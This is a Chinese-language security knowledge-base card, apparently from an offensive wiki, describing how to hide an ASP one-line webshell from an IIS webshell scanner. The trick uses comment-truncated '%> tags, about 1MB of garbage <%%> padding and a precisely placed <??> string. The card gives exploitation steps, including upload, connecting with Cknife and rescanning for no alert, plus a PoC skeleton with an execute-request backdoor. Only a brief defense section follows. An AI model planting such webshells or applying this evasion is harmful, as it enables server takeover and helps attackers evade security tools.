---
id: web-dotnet-iis-asp-webshell-quote-tag-truncation-garbage-fill-bypass
title: ASP 一句话用 '%> 注释截断 + 海量 <%%> 垃圾标签 + 指定位置 <??> + 约 0.97MB 体积绕过某 Webshell 查杀器：利用 ASP 引擎与查杀器同样“急着找第一个 %>”的解析缺陷
type: scenario
domain: web
path: web/dotnet/iis
technique: asp-webshell-quote-truncation-garbage-tag-scanner-bypass
tags:
- web
- asp
- iis
- webshell
- av-evasion
- parsing-bug
- defense-evasion
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1459
  verified_at: '2026-12-21T06:25:41+08:00'
  notes: 已对照原文与图04-08核对：'%> 截断与浏览器直接显示 execute request 文本（图04/05）、截图第269-291行结构与 <??> 位置（图06）、满屏单引号页面（图07）、Cknife 连接并列出 C:\inetpub\wwwroot\shell\ 目录（图08）、>0.97MB 与 <%%> 垃圾填充、'<% 重开块、Set X = New 类 触发、四种注释符可替换均与原文一致；查杀产品名/作者名未入卡；domain=web 与 path 首段一致；dedup 无同链既有卡。
url: /docs/web/dotnet/iis/web-dotnet-iis-asp-webshell-quote-tag-truncation-garbage-fill-bypass/
draft: false
kb_aliases:
- ASP 单引号注释截断绕过
- ASP 垃圾标签填充绕过
- <%%> 填充绕过查杀
- <??> 标记绕过
- ASP 大文件绕过查杀器
- glorysday asp
- '''%> 截断'
---

## 一句话结论

ASP 引擎进入 `<%` 后“急着找第一个 `%>`”，会忽略单引号注释符——`' %>` 实际上把代码块关掉、后面的内容全部当作 HTML 输出（浏览器页面会直接显示 `execute request(...) %>` 文本）。某 Webshell 查杀器的解析方式与此类似而被“欺骗”：把单引号注释、`'%>`/`'<%` 闭合、海量 `<%%>` 垃圾标签（文件约 >0.97MB）、在特定位置插入的 `<??>` 组合成脚本（原文 glorysday.asp）后，ASP 引擎能正常解析执行（Cknife 可连接列目录），查杀器报不出异常。

## 原理

- 原文实验：在一句话木马第二行写 `' %>`（用单引号“注释”掉 `%>`）。按 VBScript 语言语义这是无害注释，但 ASP 引擎忽略单引号注释符、遇到第一个 `%>` 就闭合代码块，`%>` 之后的内容被当作 HTML 截断输出——图 05 中浏览器页面直接显示 `execute request("<密码>") %>` 文字。
- 原文结论：ASP 引擎与查杀器的解析“如此相似”，都是进入 `<%` 就急于找 `%>` 闭合，从而造成“忽略单引号注释符 / 代码截断”。利用这一共同盲区，构造出 ASP 能解析执行、查杀器却看不出的脚本。
- 构造要素（原文明确列出的四点）：
  1. 利用注释符；
  2. 用 `'%>` 和 `'<%` 分别闭合前后标签；
  3. 填充大量垃圾 `<%%>` 标签（`<%%>` 等价于一个空脚本块：`<%` 立即被 `%>` 关闭，成片出现时作为 HTML 文本输出，页面可见满屏单引号），且**文件体积约 >0.97MB**；
  4. 必须**在一定位置**插入至少一个 `<??>` 字符串，少一个字符都不行（原文推测与查杀器内部实现的 Bug 有关，未深究）。
- 脚本尾部在 HTML 文本之后用 `'<%` 重新进入代码块，`exECuTe ReqUEst("...")` 执行请求代码，并以 `Set X = New <Class>` 触发类事件（图 06 第 285-291 行）。
- 脚本中作为注释符的单引号可替换为其他三种 VBScript 可用注释符，依然能绕过。
- 边界：依赖特定查杀器版本的解析缺陷与特定文件尺寸/`<??>` 位置；原文未给不依赖截图的最小化 PoC。

## 触发条件

- IIS 经典 ASP 站点，可上传/写入 ~1MB 的 .asp 文件到可执行目录。
- 目标 Webshell 查杀器存在上述“急于找第一个 `%>`”式解析缺陷（原文为 2018 年前后某款国产 IIS Webshell 查杀器）。
- 能请求该脚本并携带执行代码。

## 利用步骤

1. 按结构生成脚本：起始代码块（含类定义）+ `'%>` 截断 + 大量以 `'` 开头的 `<%%>` 垃圾行 + 指定位置插入 `<??>` + `'<%` 重新开块 + `exECuTe ReqUEst("密码")` + 结尾用 `Set X = New <类>` 触发。
2. 把文件大小调整到约 >0.97MB，`<??>` 放在命中绕过所需的位置（逐字符试）。
3. 上传到 ASP 目录，浏览器访问会看到大量单引号文本（HTML 输出）。
4. 用 Cknife 等一句话客户端连接，确认可执行（原文成功列出 `C:\inetpub\wwwroot\shell\` 目录）。
5. 用查杀器复扫无告警。

## PoC

结构示意（依据原文截图第 269-291 行；起始的类定义等未在截图中完整出现）：

```asp
'<% ... 类定义 / 起始代码块 ... ' %>     ← 用单引号“注释”的 %> 实际关闭代码块
'<%%><%%><%%><%%><%%> ...                  ← 每行以 ' 开头、重复填充 <%%>，整体约 >0.97MB
'<%%><%%>...<??>...<%%>                    ← 在特定位置插入 <??>，不可增减字符
'<%
exECuTe ReqUEst("pwd")
%>
<%
Set X = New [Class]
%>
```

（原文密码字段为作者 ID，此处以 `pwd` 代替；`[Class]` 为原文类名。）

## 变体与关联

- 同款查杀器的另一条绕过（`<!--"-->` 注释夹双引号，逐字节 fuzzing 得到）：[[web-dotnet-iis-asp-webshell-html-comment-quote-fuzz-bypass]]。
- 类事件（Class_Initialize/Class_Terminate）里 eval：[[web-dotnet-iis-asp-webshell-class-event-eval-bypass]]。
- Chr 偏移编码 + 解码函数 + Execute：[[web-dotnet-iis-asp-webshell-chr-offset-percent-decode-execute-bypass]]。
- 已有通用 ASP 免杀卡：[[web-dotnet-iis-asp-webshell-execute-obfuscation]]。

## 检测与防御

- 查杀器不要在第一个 `%>` 处截断，应按 ASP 语义完整解析整个文件（含注释内的标签）；对超大脚本/海量空标签做告警。
- 语法级/数据流分析（Request → execute/eval）替代正则；检测 `<%%>` 长串填充与异常 `<??>` 等非正常文本。
- Web 目录只读 + 文件完整性监控；移除不需要的 asp.dll 映射；限制上传体积并检测异常大脚本。
